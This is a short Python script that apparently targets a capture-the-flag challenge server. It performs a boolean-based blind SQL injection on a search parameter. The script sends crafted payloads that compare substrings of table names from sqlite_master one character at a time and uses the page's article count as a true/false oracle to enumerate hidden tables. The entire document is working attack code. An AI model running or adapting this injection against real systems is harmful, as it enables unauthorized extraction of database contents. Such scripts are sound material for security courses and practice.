import requests
import re
import string
import urllib.parse

URL = "http://ssof2526.challenges.cwte.me:25262/?search="
CHARSET = string.ascii_lowercase + "_"

SKIP_TABLES = {"user", "blog_post", "sqlite_master"}
COUNT_RE = re.compile(r"(\d+)\s+articles", re.IGNORECASE)

def is_true(payload):
    encoded = urllib.parse.quote(payload, safe='')
    full_url = URL + encoded
    r = requests.get(full_url)
    m = COUNT_RE.search(r.text)
    return m and int(m.group(1)) > 0


def extract_table_name(offset):
    table_name = ""
    for pos in range(1, 40):
        found = False
        for c in CHARSET:
            payload = (
                "%' AND substr((SELECT name FROM sqlite_master "
                "WHERE type='table' LIMIT 1 OFFSET {}),{},1)='{}' --"
                .format(offset, pos, c)
            )
            if is_true(payload):
                table_name += c
                print("[+] TABLE:", table_name)
                found = True
                break
        if not found:
            break
    return table_name


found_tables = []
for offset in range(0, 3):
    print("\n=== Testing OFFSET", offset)
    name = extract_table_name(offset)
    if not name:
        print("[-] No table at this offset")
        continue
    if name in SKIP_TABLES:
        print(f"[!] Ignored known table: {name}")
        continue
    print(f"NEW TABLE FOUND: {name}")
    found_tables.append(name)


print("\n==== FINAL VALID TABLES ====")
for t in found_tables:
    print(" -", t)
